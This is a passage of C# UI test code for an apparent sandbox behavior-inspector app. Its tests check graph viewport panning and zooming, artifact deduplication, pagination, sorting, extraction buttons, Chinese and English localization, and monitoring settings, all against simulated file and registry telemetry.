            @"C:\Users\admin\AppData\Roaming\AppCache\ALPHA_DROP.DLL",
            "installer.exe", 2048, 81920,
            "4e07408562bedb8b60ce05c1decfe3ad16b72230967de01f640b7e4729b49fce",
            CanExtract: true, TelemetrySource.LiveKernel));

        // 2. Create + Delete of transient .tmp -> MUST be excluded from Artifacts, STILL visible in Files tab!
        artifactFiles.Add(new TelemetryFileEvent(
            seq++, t0.AddSeconds(2), "Created",
            @"C:\Users\admin\AppData\Local\Temp\scratch_ephemeral.tmp",
            "installer.exe", 2048, 512, null, CanExtract: true, TelemetrySource.LiveKernel));
        artifactFiles.Add(new TelemetryFileEvent(
            seq++, t0.AddSeconds(4), "Deleted",
            @"C:\Users\admin\AppData\Local\Temp\scratch_ephemeral.tmp",
            "installer.exe", 2048, 0, null, CanExtract: false, TelemetrySource.LiveKernel));

        // 3. DiskDiff artifact for source filter testing.
        artifactFiles.Add(new TelemetryFileEvent(
            seq++, t0.AddSeconds(6), "Created",
            @"C:\Users\admin\AppData\Roaming\OfflineDrop\disk_forensic.bin",
            "DiskDiff", 0, 65536,
            "9f86d081884c7d659a2feaa0c55ad015a3bf4f1b2b0b822cd15d6c15b0f00a08",
            CanExtract: true, TelemetrySource.DiskDiff));

        // 4. Non-concrete device path -> ignored by Artifacts inventory.
        artifactFiles.Add(new TelemetryFileEvent(
            seq++, t0.AddSeconds(7), "Created",
            @"\Device\HarddiskVolume3\Windows\Temp\internal.dat",
            "installer.exe", 2048, 256, null, CanExtract: false, TelemetrySource.LiveKernel));

        // 5. 510 more surviving concrete artifacts (total surviving = 512 -> Page 1: 500, Page 2: 12).
        for (int i = 1; i <= 510; i++)
        {
            bool extractable = i <= 40;
            artifactFiles.Add(new TelemetryFileEvent(
                seq++, t0.AddSeconds(10 + i),
                i % 3 == 0 ? "Modified" : "Created",
                $@"C:\Users\admin\AppData\Local\Temp\payload_{i:000}.dat",
                i % 2 == 0 ? "powershell.exe" : "7z2409-x64.exe",
                i % 2 == 0 ? 3180 : 2048,
                2048L * i,
                extractable ? $"a1b2c3d4e5f60718293a4b5c6d7e8f90{i:x32}"[..64] : null,
                CanExtract: extractable,
                Source: TelemetrySource.LiveKernel));
        }

        SandboxTelemetrySnapshot richV142 = baseSnap with
        {
            Files = artifactFiles,
            LastSequence = seq + 100,
        };
        backend.SetTelemetry(ReviewSandboxId, richV142);
        backend.SetTelemetry(DevSandboxId, CreateStoppedTelemetrySnapshot(DevSandboxId, "Dev Workspace"));

        using var rail = new RecordingRailSessionController();
        using var viewModel = new MainViewModel(backend, rail);
        viewModel.Inspector.SearchDebounceDelay = TimeSpan.Zero;
        var window = new MainWindow(viewModel, ownsViewModel: false, enableBackgroundPolling: false);
        window.Show();
        try
        {
            await viewModel.RefreshStateAsync();
            viewModel.NavigateInspectorCommand.Execute(null);
            viewModel.Inspector.OpenSandboxDetailCommand.Execute(viewModel.Inspector.SelectedSandbox);
            await viewModel.Inspector.RefreshTelemetryAsync();
            viewModel.Inspector.SelectTabGraphCommand.Execute(null);
            PumpUi(window);

            InspectorView inspectorView = FindSingleDescendant<InspectorView>(window);
            BehaviorGraphCanvas graphCanvas = FindSingleDescendant<BehaviorGraphCanvas>(inspectorView);

            // 1. Capture Light & Dark Graph screenshots (showing zoom chip + infinite dot-grid canvas).
            viewModel.Notifications.Clear();
            Assert.Equal("100%", viewModel.Inspector.ZoomDisplayText);
            Assert.Equal(1.0, graphCanvas.ZoomScale, precision: 3);
            Assert.Equal(default, graphCanvas.PanOffset);
            CaptureIfRequested(window, screenshotDir, "v142-inspector-graph-light.png");

            viewModel.Settings.SetThemeDarkCommand.Execute(null);
            await viewModel.Settings.WaitForPendingSaveAsync();
            PumpUi(window);
            viewModel.Notifications.Clear();
            CaptureIfRequested(window, screenshotDir, "v142-inspector-graph-dark.png");

            viewModel.Settings.SetThemeLightCommand.Execute(null);
            await viewModel.Settings.WaitForPendingSaveAsync();
            PumpUi(window);

            // 2. Infinite Graph Viewport: empty-canvas pan updates PanOffset, wheel zoom updates ZoomScale, ResetLayout resets both!
            Point? canvasOrigin = graphCanvas.TranslatePoint(new Point(0, 0), window);
            Assert.NotNull(canvasOrigin);
            Point emptyLocal = new(24, graphCanvas.Bounds.Height - 24);
            Point dragStart = canvasOrigin.Value + emptyLocal;
            Point dragEnd = dragStart + new Point(110, -65);

            window.MouseDown(dragStart, MouseButton.Left, RawInputModifiers.None);
            window.MouseMove(dragEnd, RawInputModifiers.None);
            window.MouseUp(dragEnd, MouseButton.Left, RawInputModifiers.None);
            PumpUi(window);

            Assert.InRange(graphCanvas.PanOffset.X, 105.0, 115.0);
            Assert.InRange(graphCanvas.PanOffset.Y, -70.0, -60.0);

            Point zoomPoint = canvasOrigin.Value + new Point(graphCanvas.Bounds.Width * 0.5, graphCanvas.Bounds.Height * 0.5);
            window.MouseWheel(zoomPoint, new Vector(0, 2), RawInputModifiers.None);
            PumpUi(window);

            Assert.True(graphCanvas.ZoomScale > 1.05, $"Expected zoom > 1.05 after wheel up, got {graphCanvas.ZoomScale:F3}");
            Assert.NotEqual("100%", viewModel.Inspector.ZoomDisplayText);

            // Verify WorldToScreen / ScreenToWorld round-trip identity under pan + zoom.
            Point sampleWorld = new(240, 180);
            Point roundTripped = graphCanvas.ScreenToWorld(graphCanvas.WorldToScreen(sampleWorld));
            Assert.InRange(roundTripped.X, sampleWorld.X - 0.01, sampleWorld.X + 0.01);
            Assert.InRange(roundTripped.Y, sampleWorld.Y - 0.01, sampleWorld.Y + 0.01);

            viewModel.Inspector.ResetGraphLayoutCommand.Execute(null);
            PumpUi(window);

            Assert.Equal(default, graphCanvas.PanOffset);
            Assert.Equal(1.0, graphCanvas.ZoomScale, precision: 3);
            Assert.Equal("100%", viewModel.Inspector.ZoomDisplayText);

            // 3. Dedicated Artifacts (衍生物) Tab: deduplication, transient .tmp exclusion, Name asc default sort, ALL 6 cols sortable, search, filter, 500/page pagination, single-row extract + screenshot.
            viewModel.Inspector.SelectTabArtifactsCommand.Execute(null);
            await viewModel.Inspector.WaitForPendingPageQueryAsync();
            PumpUi(window);

            Assert.True(viewModel.Inspector.IsTabArtifacts);
            Assert.Equal(ArtifactSortColumn.Name, viewModel.Inspector.ArtifactSortColumn);
            Assert.False(viewModel.Inspector.ArtifactSortDescending);
            Assert.Equal(512, viewModel.Inspector.ActiveTotalCount);
            Assert.Equal(500, viewModel.Inspector.PagedArtifacts.Count);
            Assert.Equal(1, viewModel.Inspector.ActivePage);
            Assert.Equal(2, viewModel.Inspector.ActiveTotalPages);
            Assert.True(viewModel.Inspector.CanGoNextPage);

            // First item by Name asc must be alpha_drop.dll, deduplicated from Create + Modify preserving "Created" + merged 81920 bytes & SHA-256!
            InspectorArtifactRow firstArtifact = viewModel.Inspector.PagedArtifacts[0];
            Assert.Equal("alpha_drop.dll", firstArtifact.FileName);
            Assert.Equal("Created", firstArtifact.InitialAction);
            Assert.Equal(81920, firstArtifact.SizeBytes);
            Assert.Equal("4e07408562bedb8b60ce05c1decfe3ad16b72230967de01f640b7e4729b49fce", firstArtifact.Sha256);

            // Transient .tmp must NOT exist in Artifacts across either page, while remaining visible in Files tab!
            Assert.DoesNotContain(viewModel.Inspector.PagedArtifacts, a => a.FileName.Contains("scratch_ephemeral", StringComparison.OrdinalIgnoreCase));
            viewModel.Inspector.NextPageCommand.Execute(null);
            await viewModel.Inspector.WaitForPendingPageQueryAsync();
            PumpUi(window);
            Assert.Equal(2, viewModel.Inspector.ActivePage);
            Assert.Equal(12, viewModel.Inspector.PagedArtifacts.Count);
            Assert.DoesNotContain(viewModel.Inspector.PagedArtifacts, a => a.FileName.Contains("scratch_ephemeral", StringComparison.OrdinalIgnoreCase));
            viewModel.Inspector.PreviousPageCommand.Execute(null);
            PumpUi(window);
            Assert.Equal(1, viewModel.Inspector.ActivePage);

            // Select first artifact row -> opens right-side Detail Drawer showing SHA-256 and Extract button; capture screenshot!
            viewModel.Inspector.SelectArtifactRowCommand.Execute(firstArtifact);
            PumpUi(window);
            Assert.True(viewModel.Inspector.HasDetailDrawer);
            Assert.Equal("alpha_drop.dll", viewModel.Inspector.SelectedDetail!.Title);
            Assert.Contains("4e07408562bedb8b", viewModel.Inspector.SelectedDetail.MonospaceText, StringComparison.Ordinal);
            Assert.True(viewModel.Inspector.SelectedDetail.CanExtractArtifact);

            viewModel.Notifications.Clear();
            CaptureIfRequested(window, screenshotDir, "v142-inspector-artifacts.png");

            // Inline single-row extract button dispatches ExtractArtifacts for that exact artifact path.
            int extractCountBefore = backend.SentRequests.Count(r => r.Command == IpcCommands.ExtractArtifacts);
            await viewModel.Inspector.ExtractSingleArtifactRowCommand.ExecuteAsync(firstArtifact);
            PumpUi(window);
            List<IpcRequest> newExtracts = backend.SentRequests
                .Where(r => r.Command == IpcCommands.ExtractArtifacts)
                .Skip(extractCountBefore)
                .ToList();
            IpcRequest rowExtract = Assert.Single(newExtracts);
            Assert.Equal(firstArtifact.Path, Assert.Single(rowExtract.ExtractArtifacts!.GuestPaths!));

            // ALL 6 Artifacts columns sortable (Name, Path, Process, Size, LastWrite, Action).
            foreach (string col in new[] { "Path", "Process", "Size", "LastWrite", "Action", "Name" })
            {
                viewModel.Inspector.SortArtifactsByCommand.Execute(col);
                Assert.False(viewModel.Inspector.ArtifactSortDescending);
                viewModel.Inspector.SortArtifactsByCommand.Execute(col);
                Assert.True(viewModel.Inspector.ArtifactSortDescending);
            }

            // Filter presets: DiskScan & Extractable + Search box.
            viewModel.Inspector.ApplyFilterPresetCommand.Execute(
                viewModel.Inspector.ActiveTabPresets.Single(p => p.Key == "DiskScan"));
            await viewModel.Inspector.WaitForPendingPageQueryAsync();
            Assert.True(viewModel.Inspector.HasActiveTabFilters);
            Assert.Single(viewModel.Inspector.PagedArtifacts);
            Assert.Equal("disk_forensic.bin", viewModel.Inspector.PagedArtifacts[0].FileName);

            viewModel.Inspector.ApplyFilterPresetCommand.Execute(
                viewModel.Inspector.ActiveTabPresets.Single(p => p.Key == "Extractable"));
            await viewModel.Inspector.WaitForPendingPageQueryAsync();
            Assert.True(viewModel.Inspector.HasActiveTabFilters);
            Assert.NotEmpty(viewModel.Inspector.PagedArtifacts);
            Assert.All(viewModel.Inspector.PagedArtifacts, a => Assert.True(a.CanExtract));

            viewModel.Inspector.ClearTabFilters(TelemetryPageTab.Artifacts);
            await viewModel.Inspector.WaitForPendingPageQueryAsync();
            Assert.False(viewModel.Inspector.HasActiveTabFilters);
            viewModel.Inspector.ArtifactSearchText = "alpha_drop";
            await viewModel.Inspector.WaitForPendingPageQueryAsync();
            Assert.Single(viewModel.Inspector.PagedArtifacts);
            viewModel.Inspector.ArtifactSearchText = string.Empty;
            await viewModel.Inspector.WaitForPendingPageQueryAsync();

            // Verify transient .tmp is STILL visible in chronological Files tab.
            viewModel.Inspector.SelectTabFilesCommand.Execute(null);
            viewModel.Inspector.FileSearchText = "scratch_ephemeral.tmp";
            Assert.Equal(2, viewModel.Inspector.PagedFiles.Count);
            viewModel.Inspector.FileSearchText = string.Empty;
            viewModel.Inspector.CloseDetailDrawerCommand.Execute(null);

            // 4. Settings -> Behavior Analysis section (default toggle + storage quota) + per-sandbox monitoring toggle + Inspector disabled banner!
            viewModel.NavigateSettingsCommand.Execute(null);
            PumpUi(window);

            Assert.True(viewModel.Settings.EnableBehaviorMonitoring);
            Assert.Equal(1024, viewModel.Settings.SelectedMaxTelemetryStorage?.ValueMb);
            ScrollViewer? settingsScroll = FindSingleDescendant<SettingsView>(window).FindControl<ScrollViewer>("SettingsScrollViewer");
            Assert.NotNull(settingsScroll);
            settingsScroll.Offset = new Vector(0, 760);
            PumpUi(window);
            viewModel.Notifications.Clear();
            CaptureIfRequested(window, screenshotDir, "v142-settings-behavior.png");

            // Toggle OFF global default -> persists EnableBehaviorMonitoring = false (default for new sandboxes).
            viewModel.Settings.EnableBehaviorMonitoring = false;
            await viewModel.Settings.WaitForPendingSaveAsync();
            PumpUi(window);

            Assert.False(backend.SentRequests.Last(r => r.Command == IpcCommands.UpdateSettings).Settings?.EnableBehaviorMonitoring);

            // Inspector displays calm hairline disabled banner on stopped DevSandbox (which inherits global false), while keeping Offline scan usable.
            viewModel.NavigateInspectorCommand.Execute(null);
            viewModel.Inspector.SelectSandboxById(DevSandboxId);
            await viewModel.Inspector.RefreshTelemetryAsync();
            PumpUi(window);

            inspectorView = FindSingleDescendant<InspectorView>(window);
            Assert.False(viewModel.Inspector.IsMonitoringEnabled);
            Assert.True(viewModel.Inspector.IsMonitoringDisabled);
            Border? disabledBanner = inspectorView.FindControl<Border>("MonitoringDisabledBanner");
            Assert.NotNull(disabledBanner);
            Assert.True(disabledBanner.IsVisible);
            Assert.True(viewModel.Inspector.CanRunOfflineScan);
            AssertNoJargonInVisibleText(inspectorView);

            // Clicking banner link navigates directly to Sandboxes -> General tab for this sandbox!
            viewModel.Inspector.OpenSelectedSandboxSettingsCommand.Execute(null);
            PumpUi(window);
            Assert.Equal(NavigationSection.Sandboxes, viewModel.CurrentSection);
            Assert.Equal(SandboxDetailTab.General, viewModel.Sandboxes.SelectedDetailTab);

            // Re-enable cleanly on that sandbox -> remounted InspectorView hides the banner.
            viewModel.Sandboxes.EditEnableBehaviorMonitoring = true;
            await viewModel.Sandboxes.WaitForPendingSaveAsync();
            viewModel.NavigateInspectorCommand.Execute(null);
            await viewModel.Inspector.RefreshTelemetryAsync();
            PumpUi(window);
            InspectorView remountedInspectorView = FindSingleDescendant<InspectorView>(window);
            Border? remountedBanner = remountedInspectorView.FindControl<Border>("MonitoringDisabledBanner");
            Assert.NotNull(remountedBanner);
            Assert.True(viewModel.Inspector.IsMonitoringEnabled);
            Assert.False(remountedBanner.IsVisible);
        }
        finally
        {
            window.AllowExit = true;
            window.Close();
        }
    }

    [AvaloniaFact]
    public async Task InspectorAuditRegressionsDiskScanLocalizationArtifactStateAndGraphViewportStability()
    {
        SandvisorLocalizer.SetLanguage(SandvisorLocalizer.SimplifiedChineseLanguageCode);

        DateTimeOffset t0 = DateTimeOffset.UtcNow.AddMinutes(-2);
        SandvisorStateDocument seed = CreateSeedState("zh-CN");
        var extractGate = new TaskCompletionSource<bool>(TaskCreationOptions.RunContinuationsAsynchronously);
        bool gateNextExtract = false;

        var backend = new RecordingBackendClient(seed, CreateSeedRunning())
        {
            CustomHandler = async (request, ct) =>
            {
                if (request.Command == IpcCommands.ExtractArtifacts && gateNextExtract)
                {
                    gateNextExtract = false;
                    await extractGate.Task.WaitAsync(ct);
                }

                return null;
            },
        };

        SandboxTelemetrySnapshot initialSnap = CreateRichTelemetrySnapshot(ReviewSandboxId, "7-Zip Review Lab", isRunning: true);
        List<TelemetryFileEvent> files =
        [
            // 1. Live created file with PID > 0 followed by generic DiskDiff event -> MUST keep real process attribution.
            new(1, t0.AddSeconds(1), "Created", @"C:\Users\admin\Downloads\keep_pid.bin",
                "installer.exe", 2048, 4096, "1111111111111111111111111111111111111111111111111111111111111111",
                CanExtract: true, Source: TelemetrySource.LiveKernel),
            new(2, t0.AddSeconds(2), "Modified", @"C:\Users\admin\Downloads\keep_pid.bin",
                "DiskDiff", 0, 4096, "1111111111111111111111111111111111111111111111111111111111111111",
                CanExtract: true, Source: TelemetrySource.DiskDiff),

            // 2. Live created file with ProcessName only (ProcessId == 0) followed by generic DiskDiff -> MUST keep real process name.
            new(3, t0.AddSeconds(3), "Created", @"C:\Users\admin\Downloads\keep_name_only.bin",
                "custom_agent.exe", 0, 2048, null,
                CanExtract: true, Source: TelemetrySource.LiveKernel),
            new(4, t0.AddSeconds(4), "Modified", @"C:\Users\admin\Downloads\keep_name_only.bin",
                "DiskDiff", 0, 2048, null,
                CanExtract: true, Source: TelemetrySource.DiskDiff),

            // 3. Pure DiskDiff file with raw "DiskDiff" processName -> MUST display localized Disk scan label and not store literal "DiskDiff".
            new(5, t0.AddSeconds(5), "Created", @"C:\Users\admin\AppData\Roaming\offline_only.bin",
                "DiskDiff", 0, 8192, "2222222222222222222222222222222222222222222222222222222222222222",
                CanExtract: true, Source: TelemetrySource.DiskDiff),

            // 4. Created with SHA-256 then live Modified without SHA-256 -> MUST clear stale SHA-256.
            new(6, t0.AddSeconds(6), "Created", @"C:\Users\admin\Downloads\mutated.txt",
                "notepad.exe", 3180, 128, "3333333333333333333333333333333333333333333333333333333333333333",
                CanExtract: true, Source: TelemetrySource.LiveKernel),
            new(7, t0.AddSeconds(7), "Modified", @"C:\Users\admin\Downloads\mutated.txt",
                "notepad.exe", 3180, 256, null,
                CanExtract: true, Source: TelemetrySource.LiveKernel),

            // 5. Non-extractable artifact for inline button disable check.
            new(8, t0.AddSeconds(8), "Created", @"C:\Users\admin\Downloads\locked_item.dat",
                "installer.exe", 2048, 512, null,
                CanExtract: false, Source: TelemetrySource.LiveKernel),
        ];

        List<TelemetryRegistryEvent> registry =
        [
            .. initialSnap.Registry,
            new(90, t0.AddSeconds(9), "SetValue", @"HKCU\Software\Microsoft\Windows\CurrentVersion\Run",
                "OfflineEntry", @"C:\Users\admin\AppData\Roaming\offline_only.bin",
                "DiskDiff", 0, IsPersistence: true, Source: TelemetrySource.DiskDiff),
        ];

        SandboxTelemetrySnapshot auditSnap = initialSnap with
        {
            Files = files,
            Registry = registry,
            LastSequence = 100,
        };
        backend.SetTelemetry(ReviewSandboxId, auditSnap);

        using var rail = new RecordingRailSessionController();
        using var viewModel = new MainViewModel(backend, rail);
        viewModel.Inspector.SearchDebounceDelay = TimeSpan.Zero;
        var window = new MainWindow(viewModel, ownsViewModel: false, enableBackgroundPolling: false);
        window.Show();
        try
        {
            await viewModel.RefreshStateAsync();
            viewModel.NavigateInspectorCommand.Execute(null);
            viewModel.Inspector.OpenSandboxDetailCommand.Execute(viewModel.Inspector.SelectedSandbox);
            await viewModel.Inspector.RefreshTelemetryAsync();
            viewModel.Inspector.SelectTabGraphCommand.Execute(null);
            PumpUi(window);

            InspectorView inspectorView = FindSingleDescendant<InspectorView>(window);
            BehaviorGraphCanvas graphCanvas = FindSingleDescendant<BehaviorGraphCanvas>(inspectorView);

            // --- Finding 6: Opening & closing Detail Drawer while zoomed/panned must NOT re-layout or shift BasePositions ---
            Point? canvasOrigin = graphCanvas.TranslatePoint(new Point(0, 0), window);
            Assert.NotNull(canvasOrigin);
            Point zoomPoint = canvasOrigin.Value + new Point(graphCanvas.Bounds.Width * 0.5, graphCanvas.Bounds.Height * 0.5);
            window.MouseWheel(zoomPoint, new Vector(0, 2), RawInputModifiers.None);
            PumpUi(window);

            Dictionary<string, Point> baselinePositions = viewModel.Inspector.GraphModel.Nodes
                .ToDictionary(static n => n.Id, static n => n.BasePosition, StringComparer.Ordinal);
            double widthBeforeDrawer = graphCanvas.Bounds.Width;
            Assert.True(widthBeforeDrawer > 500);

            BehaviorGraphNode firstProcNode = viewModel.Inspector.GraphModel.Nodes.First(n => n.Kind == BehaviorGraphNodeKind.Process);
            viewModel.Inspector.SelectGraphNode(firstProcNode);
            PumpUi(window);

            Assert.True(viewModel.Inspector.HasDetailDrawer);
            // B+C Hybrid workspace-level floating overlay sheet must NOT squeeze or reflow Graph canvas width!
            Assert.Equal(widthBeforeDrawer, graphCanvas.Bounds.Width, precision: 1);
            foreach (BehaviorGraphNode node in viewModel.Inspector.GraphModel.Nodes)
            {
                Assert.Equal(baselinePositions[node.Id], node.BasePosition);
            }

            viewModel.Inspector.CloseDetailDrawerCommand.Execute(null);
            PumpUi(window);
            Assert.False(viewModel.Inspector.HasDetailDrawer);
            foreach (BehaviorGraphNode node in viewModel.Inspector.GraphModel.Nodes)
            {
                Assert.Equal(baselinePositions[node.Id], node.BasePosition);
            }

            // --- Finding 9: Wheel zoom during an active pan preserves pan offset on subsequent pointer move ---
            viewModel.Inspector.ResetGraphLayoutCommand.Execute(null);
            PumpUi(window);

            Point emptyLocal = new(24, graphCanvas.Bounds.Height - 24);
            Point panStart = canvasOrigin.Value + emptyLocal;
            Point panMid = panStart + new Point(80, -40);
            Point panEnd = panMid + new Point(22, -14);

            window.MouseDown(panStart, MouseButton.Left, RawInputModifiers.None);
            window.MouseMove(panMid, RawInputModifiers.None);
            PumpUi(window);

            // Zoom while left button is still held down (active pan).
            window.MouseWheel(panMid, new Vector(0, 2), RawInputModifiers.None);
            PumpUi(window);
            Vector panRightAfterWheel = graphCanvas.PanOffset;

            // Continue dragging after wheel zoom — must move smoothly from panRightAfterWheel with zero snap-back!
            window.MouseMove(panEnd, RawInputModifiers.None);
            PumpUi(window);

            Assert.InRange(graphCanvas.PanOffset.X, panRightAfterWheel.X + 21.0, panRightAfterWheel.X + 23.0);
            Assert.InRange(graphCanvas.PanOffset.Y, panRightAfterWheel.Y - 15.0, panRightAfterWheel.Y - 13.0);

            window.MouseUp(panEnd, MouseButton.Left, RawInputModifiers.None);
            PumpUi(window);

            // --- Finding 1 & Finding 8: DiskDiff localized display, live language refresh, search, non-overwrite, and stale Sha256 clear ---
            viewModel.Inspector.SelectTabArtifactsCommand.Execute(null);
            PumpUi(window);

            InspectorArtifactRow keepPidRow = Assert.Single(viewModel.Inspector.PagedArtifacts, a => a.FileName == "keep_pid.bin");
            Assert.Equal("installer.exe (2048)", keepPidRow.ProcessDisplay);

            InspectorArtifactRow keepNameRow = Assert.Single(viewModel.Inspector.PagedArtifacts, a => a.FileName == "keep_name_only.bin");
            Assert.Equal("custom_agent.exe", keepNameRow.ProcessDisplay);

            InspectorArtifactRow diskScanRow = Assert.Single(viewModel.Inspector.PagedArtifacts, a => a.FileName == "offline_only.bin");
            Assert.Null(diskScanRow.Item.ProcessName);
            Assert.Equal("磁盘取证", diskScanRow.ProcessDisplay);

            InspectorArtifactRow mutatedRow = Assert.Single(viewModel.Inspector.PagedArtifacts, a => a.FileName == "mutated.txt");
            Assert.Null(mutatedRow.Sha256);

            // Detail drawer for DiskDiff artifact also displays localized label, never "DiskDiff".
            viewModel.Inspector.SelectArtifactRowCommand.Execute(diskScanRow);
            PumpUi(window);
            Assert.Contains(
                viewModel.Inspector.SelectedDetail!.Metadata,
                f => string.Equals(f.Value, "磁盘取证", StringComparison.Ordinal));
            AssertNoJargonInVisibleText(inspectorView);

            // Live language switch updates ProcessDisplay on existing Artifact, File, and Registry rows!
            bool artifactProcessNotified = false;
            diskScanRow.PropertyChanged += (_, args) =>
            {
                if (args.PropertyName == nameof(InspectorArtifactRow.ProcessDisplay))
                {
                    artifactProcessNotified = true;
                }
            };

            SandvisorLocalizer.SetLanguage(SandvisorLocalizer.EnglishLanguageCode);
            PumpUi(window);
            Assert.True(artifactProcessNotified);
            Assert.Equal("Disk scan", diskScanRow.ProcessDisplay);
            Assert.Contains(
                viewModel.Inspector.SelectedDetail!.Metadata,
                f => string.Equals(f.Value, "Disk scan", StringComparison.Ordinal));

            // Searching localized Disk scan label finds DiskDiff rows in Artifacts, Files, and Registry.
            viewModel.Inspector.ArtifactSearchText = "Disk scan";
            Assert.Single(viewModel.Inspector.PagedArtifacts, a => a.FileName == "offline_only.bin");
            viewModel.Inspector.ArtifactSearchText = string.Empty;

            viewModel.Inspector.SelectTabFilesCommand.Execute(null);
            PumpUi(window);
            Assert.Contains(viewModel.Inspector.PagedFiles, f => f.Path.EndsWith("offline_only.bin", StringComparison.OrdinalIgnoreCase) && f.ProcessDisplay == "Disk scan");
            viewModel.Inspector.FileSearchText = "Disk scan";
            Assert.Contains(viewModel.Inspector.PagedFiles, f => f.Path.EndsWith("offline_only.bin", StringComparison.OrdinalIgnoreCase));
            viewModel.Inspector.FileSearchText = string.Empty;

            viewModel.Inspector.SelectTabRegistryCommand.Execute(null);
            PumpUi(window);
            Assert.Contains(viewModel.Inspector.PagedRegistry, r => r.Record.ValueName == "OfflineEntry" && r.ProcessDisplay == "Disk scan");
            viewModel.Inspector.RegistrySearchText = "Disk scan";
            Assert.Single(viewModel.Inspector.PagedRegistry);
            viewModel.Inspector.RegistrySearchText = string.Empty;

            // Verify live language switch raises PropertyChanged(ProcessDisplay) on currently paged File & Registry rows.
            InspectorFileRow currentDiskFileRow = Assert.Single(viewModel.Inspector.PagedFiles, f => f.Path.EndsWith("offline_only.bin", StringComparison.OrdinalIgnoreCase));
            InspectorRegistryRow currentDiskRegRow = Assert.Single(viewModel.Inspector.PagedRegistry, r => r.Record.ValueName == "OfflineEntry");
            bool fileProcessNotified = false;
            bool regProcessNotified = false;
            currentDiskFileRow.PropertyChanged += (_, args) =>
            {
                if (args.PropertyName == nameof(InspectorFileRow.ProcessDisplay))
                {
                    fileProcessNotified = true;
                }
            };
            currentDiskRegRow.PropertyChanged += (_, args) =>
            {
                if (args.PropertyName == nameof(InspectorRegistryRow.ProcessDisplay))
                {
                    regProcessNotified = true;
                }
            };

            SandvisorLocalizer.SetLanguage(SandvisorLocalizer.SimplifiedChineseLanguageCode);
            PumpUi(window);
            Assert.True(fileProcessNotified);
            Assert.True(regProcessNotified);
            Assert.Equal("磁盘取证", currentDiskFileRow.ProcessDisplay);
            Assert.Equal("磁盘取证", currentDiskRegRow.ProcessDisplay);

            // --- Finding 11: Inline Artifacts Extract button disables while IsExtracting == true ---
            viewModel.Inspector.SelectTabArtifactsCommand.Execute(null);
            PumpUi(window);

            InspectorArtifactRow extractableRow = Assert.Single(viewModel.Inspector.PagedArtifacts, a => a.FileName == "keep_pid.bin");
            InspectorArtifactRow nonExtractableRow = Assert.Single(viewModel.Inspector.PagedArtifacts, a => a.FileName == "locked_item.dat");
            Assert.True(viewModel.Inspector.ExtractSingleArtifactRowCommand.CanExecute(extractableRow));
            Assert.False(viewModel.Inspector.ExtractSingleArtifactRowCommand.CanExecute(nonExtractableRow));

            Button extractableBtn = inspectorView
                .GetVisualDescendants()
                .OfType<Button>()
                .Single(b => ReferenceEquals(b.CommandParameter, extractableRow));
            Button nonExtractableBtn = inspectorView
                .GetVisualDescendants()
                .OfType<Button>()
                .Single(b => ReferenceEquals(b.CommandParameter, nonExtractableRow));

            Assert.True(extractableBtn.IsEffectivelyEnabled);
            Assert.False(nonExtractableBtn.IsEffectivelyEnabled);

            gateNextExtract = true;
            Task extractTask = viewModel.Inspector.ExtractAllArtifactsCommand.ExecuteAsync(null);
            PumpUi(window);

            Assert.True(viewModel.Inspector.IsExtracting);
            Assert.False(viewModel.Inspector.ExtractSingleArtifactRowCommand.CanExecute(extractableRow));
            Assert.False(extractableBtn.IsEffectivelyEnabled);

            extractGate.SetResult(true);
            await extractTask;
            PumpUi(window);

            Assert.False(viewModel.Inspector.IsExtracting);
            Assert.True(viewModel.Inspector.ExtractSingleArtifactRowCommand.CanExecute(extractableRow));
            Assert.True(extractableBtn.IsEffectivelyEnabled);
            Assert.False(nonExtractableBtn.IsEffectivelyEnabled);

            // --- Finding 7: Deleting an open artifact closes the Detail Drawer ---
            viewModel.Inspector.SelectArtifactRowCommand.Execute(extractableRow);
            PumpUi(window);
            Assert.True(viewModel.Inspector.HasDetailDrawer);
            Assert.Equal(extractableRow.ItemKey, viewModel.Inspector.SelectedDetail!.ItemKey);

            SandboxTelemetrySnapshot afterDeleteSnap = auditSnap with
            {
                Files =
                [
                    .. auditSnap.Files,
                    new TelemetryFileEvent(
                        Sequence: 101,
                        TimestampUtc: t0.AddSeconds(20),
                        Action: "Deleted",
                        Path: extractableRow.Path,
                        ProcessName: "installer.exe",
                        ProcessId: 2048,
                        SizeBytes: 0,
                        Sha256: null,
                        CanExtract: false,
                        Source: TelemetrySource.LiveKernel),
                ],
                LastSequence = 101,
            };
            backend.SetTelemetry(ReviewSandboxId, afterDeleteSnap);
            await viewModel.Inspector.RefreshTelemetryAsync();
            PumpUi(window);

            Assert.False(viewModel.Inspector.HasDetailDrawer);
            Assert.Null(viewModel.Inspector.SelectedDetail);
        }
        finally
        {
            window.AllowExit = true;
            window.Close();
        }
    }

    [AvaloniaFact]
    public async Task Round2InspectorNavigationSettingsAndCopyStepEndToEnd()
    {
        SandvisorLocalizer.SetLanguage(SandvisorLocalizer.SimplifiedChineseLanguageCode);
        string? screenshotDir = Environment.GetEnvironmentVariable("SANDVISOR_CAPTURE_SCREENSHOTS");

        DateTimeOffset now = DateTimeOffset.UtcNow;
        SandvisorStateDocument seedState = CreateSeedState(SandvisorLocalizer.SimplifiedChineseLanguageCode);
        List<RunningSandboxInfo> seedRunning = CreateSeedRunning();

        // Build rich multi-page telemetry (>120 rows) so Graph -> "查看详情" jumps across pages (Page 3!).
        var processes = new List<TelemetryProcessRecord>
        {
            new(1001, 400, "rufus-4.15.exe", @"C:\SandvisorIncoming\rufus-4.15.exe", "\"C:\\SandvisorIncoming\\rufus-4.15.exe\"", now.AddMinutes(-3), null, null, true, true, TelemetrySource.LiveKernel),
            new(2042, 1001, "AppInstaller.exe", @"C:\Program Files\WindowsApps\Microsoft.DesktopAppInstaller_1.24.0.0_x64__8wekyb3d8bbwe\AppInstaller.exe", "\"AppInstaller.exe\" \"C:\\SandvisorIncoming\\pkg.msix\"", now.AddMinutes(-2), null, null, true, false, TelemetrySource.LiveKernel),
        };
        for (int p = 3; p <= 60; p++)
        {
            processes.Add(new TelemetryProcessRecord(
                3000 + p,
                1001,
                $"worker-{p:00}.exe",
                $@"C:\SandvisorIncoming\workers\worker-{p:00}.exe",
                null,
                now.AddSeconds(-120 + p),
                now.AddSeconds(-60 + p),
                0,
                false,
                false,
                TelemetrySource.LiveKernel));
        }

        // Put target extractable file on Page 3 (Sequence 1018 -> index 1017 at PageSize=500 -> Page 3).
        var files = new List<TelemetryFileEvent>(1050);
        for (int i = 1; i <= 1050; i++)
        {
            bool isTarget = i == 1018;
            files.Add(new TelemetryFileEvent(
                Sequence: i,
                TimestampUtc: now.AddSeconds(-1100 + i),
                ProcessId: isTarget ? 2042 : 1001,
